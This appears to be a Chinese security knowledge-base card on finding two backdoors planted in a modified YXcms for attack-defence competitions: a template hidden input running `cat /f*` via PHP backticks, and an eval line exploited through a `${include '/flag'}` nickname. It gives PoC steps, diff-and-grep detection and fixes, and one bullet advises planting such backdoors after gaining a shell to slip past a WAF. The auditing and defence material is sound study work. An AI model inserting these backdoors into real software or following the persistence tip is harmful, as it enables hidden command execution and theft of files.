---
id: code-analysis-source-audit-awd-backdoor-template-placeholder-backtick-eval-variable-include
title: 源码预置隐蔽后门审计（赛题改码场景）：模板 hidden input placeholder 嵌反引号 cat /f* 执行回显，与 eval("echo ${auth['nickname']};") 变量插值——改昵称 ${include '/flag'} 读文件；官方源码 diff + flag/cat/eval/exec 关键词 grep
type: scenario
domain: code-analysis
path: code-analysis/static/source-audit
technique: awd-planted-backdoor-template-placeholder-backtick-eval-variable-include
tags:
- source-audit
- backdoor
- awd
- php
- template
- hidden-input
- backtick
- eval
- variable-variable
- source-diff
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1311
  verified_at: '2026-12-15T21:49:58+08:00'
  notes: 已对照原文全文与12张图核对：extend_guestbook.php 与官方 diff 新增 hidden input placeholder=<?php echo `cat /f*`;?>（留言本页 DevTools 见 placeholder=this_is_flag）、index_welcome.php diff 为 eval("echo ${auth['nickname']};"))、资料完善昵称 ${include '/flag'} 后会员页显示 当前用户:this_is_flag，均与原文一致；3 张被合并草稿(YXcms XSS/delpic 任意文件删除/模板1.php getshell)对应的既有卡均存在；path=code-analysis/static/source-audit 与 domain=code-analysis 合法；无 sources/source_url；无 CTF/比赛名（AWD 为赛制通用词，原文亦无具体赛事名）；原文无 CVE/无受影响版本，未 set-versions；未验证点：eval 中 ${include '/flag'} 的变量变量求值解释为机制说明，未在本地 PHP 复现
url: /docs/code-analysis/static/source-audit/code-analysis-source-audit-awd-backdoor-template-placeholder-backtick-eval-variable-include/
draft: false
kb_aliases:
- 源码预置后门审计
- AWD 后门审计
- 模板隐藏反引号后门
- hidden input placeholder 反引号
- eval 变量插值后门
- 昵称 ${include /flag} 变量插值
- 官方源码 diff 找后门
- AWD 隐蔽后门留后门思路
---

## 一句话结论

AWD 类赛题/被改过的 CMS 源码常在官方版本上改几行埋隐蔽后门：一是留言本模板 `extend_guestbook.php` 多出一个 `<input type="hidden" class="input" name="qq" placeholder="<?php echo \`cat /f*\`;?>" />`，页面渲染时反引号执行命令、结果写进 placeholder（访问留言本页即见 `placeholder="this_is_flag"`）；二是会员欢迎页 `index_welcome.php` 被改成 `<?php eval("echo ${auth['nickname']};");?>`, 注册登录后在「资料完善」把昵称改为 `${include '/flag'}`，访问会员主页即把 flag 文件内容输出在「当前用户:」处。发现办法是赛前备份官方源码做 diff，再全局 grep `flag`、`cat`、`eval`、`exec` 等敏感词；反之，拿到 shell 后若对方有 WAF、PHP 木马不好使，也可借正常功能模板插这类隐藏后门。

## 原理

- **后门一：模板属性里的反引号命令执行**。官方 `protected/apps/default/view/default/extend_guestbook.php` 的 QQ 输入框只有 `<input type="text" class="input" name="qq" placeholder="QQ号" />`；赛题版多出一行 `<input type="hidden" class="input" name="qq" placeholder="<?php echo \`cat /f*\`;?>" />`（与官方源码 Beyond Compare 对比高亮新增行）。PHP 模板里反引号是 shell 执行语法，页面渲染时跑 `cat /f*`，输出填进隐藏 input 的 placeholder 属性；访问留言本页面查看 HTML 即可看到 `placeholder="this_is_flag"`（命令输出）。
- **后门二：eval 中 `${...}` 变量变量插值**。官方 `protected/apps/member/view/index_welcome.php` 用 `{$auth['nickname']}` 输出昵称；赛题版改为 `<?php eval("echo ${auth['nickname']};");?>`。`eval` 的参数是双引号字符串，先做变量插值把数据库里的 `nickname` 原样拼进代码再执行；攻击者注册登录，在「账户管理 → 资料完善」把昵称改为 `${include '/flag'}`，`eval` 得到 `echo ${include '/flag'};`——PHP 代码里的 `${expr}` 变量变量语法会对表达式求值，`include '/flag'` 把文件内容输出（再返回 1 当变量名），会员页「当前用户:」处便显示 flag 内容（文章见「当前用户:this_is_flag」）。正常昵称 `zzz` 时页面只是显示 zzz。
- **审计/发现方法**：赛前先备份官方源码；把赛题源码与官方版本做 Beyond Compare/diff，只看新增/改动行即可定位（后门一就藏在模板一行 hidden input 里，后门二是一行模板输出改写）；再全局搜索 `flag`、`cat`、`eval`、`exec` 等敏感关键词（"很有可能不是简单的一句话木马"）。只有单份源码时，也可按关键词与模板里异常出现的 `<?php`/反引号排查。
- **留后门思路（反向）**：拿到 shell 后对方上了 WAF、PHP 一句话木马不好使时，可通过正常功能点/模板插入此类后门——如在前台表单模板加 `<input type="hidden" placeholder="<?php echo \`cat /目录/f* \`;?>" />`，借正常页面渲染执行命令并回显到页面属性，隐蔽性很高。
- 原文场景：YXcms 1.4.7 改版（官方版另有留言本存储型 XSS、photo/delpic 任意文件删除、后台前台模板新增 php 文件 getshell 等漏洞，赛方还设置了后台弱口令）。

## 触发条件

- 目标为赛题/被改过的 CMS 源码（文章为 YXcms 1.4.7 改版）。
- 后门一：能访问前台留言本页面（`index.php?r=default/column/index&col=guestbook`），模板中存在该 hidden input 行。
- 后门二：站点开放用户注册/登录并能修改昵称，且能访问会员欢迎页（`index.php?r=member/index/index`）；`auth.nickname` 来自数据库且未过滤。
- 审计侧：能拿到赛题源码与官方源码/可做 diff，或能全局搜索源码关键词。

## 利用步骤

1. 拿到源码先备份，与官方源码 diff（Beyond Compare）或用关键词 `flag`/`cat`/`eval`/`exec` 全局搜索，定位新增/改动行。
2. 后门一：访问留言本页面，查看页面源码中的隐藏 input：`<input type="hidden" class="input" name="qq" placeholder="<?php echo \`cat /f*\`;?>" />`；渲染后 placeholder 值即 `cat /f*` 的输出（如 `this_is_flag`）。
3. 后门二：注册普通账号并登录 → 「账户管理 → 资料完善」→ 昵称改为 `${include '/flag'}` → 保存；访问会员主页 `index.php?r=member/index/index`，「当前用户:」处显示 flag 文件内容。
4. 修复：后门一删除该 hidden input 行；后门二把 `<?php eval("echo ${auth['nickname']};");?>` 改回 `{$auth['nickname']}`（官方源码写法）。

## PoC

```text
# 后门一：模板 extend_guestbook.php 多出的隐藏 input（反引号命令执行，结果回显在 placeholder）
<input type="hidden" class="input" name="qq" placeholder="<?php echo `cat /f*`;?>" />
访问留言本页 -> 页面源码：<input type="hidden" ... placeholder="this_is_flag" />

# 后门二：会员欢迎页 index_welcome.php 被改为 eval 变量插值
<?php eval("echo ${auth['nickname']};");?>
注册登录 -> 资料完善 -> 昵称改为 ${include '/flag'}
访问 /index.php?r=member/index/index -> 当前用户:this_is_flag
```

## 变体与关联

- 变体：同类隐蔽后门可藏在任意正常模板属性/注释/JS 字符串（反引号、`system`、`assert` 等）；`eval` 的注入位可换成 `${$input}` 等变量变量写法，`${expr}` 能求值任意表达式。
- 关联：[[web-php-rce-double-quoted-complex-syntax-interpolation-eval-injection]]（PHP 双引号字符串复杂语法 `${...}` 注入）、[[code-analysis-source-audit-flask-view-popen-base64-backdoor]]（源码预置后门另一例）、[[web-php-rce-md5-gated-copy-php-input-backdoor]]（CMS 源码内置 copy 后门）、[[defense-incident-response-source-diff-md5-webshell-hunt]]（源码基线对比/哈希找 webshell）、[[ctf-web-awd-harvest-reuse-opponent-webshell]]（AWD 对手后门收割）。

## 检测与防御

- 检测：赛题/线上源码与官方基线 diff 出现新增模板行；代码/模板出现 `flag`、`cat`、`eval`、`exec`、反引号等关键词；留言本等页面 HTML 出现异常 placeholder 值或命令输出；昵称等用户字段出现 `${...}`、`<?php` 表达式内容。
- 防御：生产禁用在线模板编辑与演示代码；模板文件做完整性基线（哈希）监控；用户输入统一转义输出、禁止把含用户数据的字符串交 `eval`；限定进程对 `/flag` 等敏感文件的读权限；AWD 赛前备份官方源码并逐文件 diff。
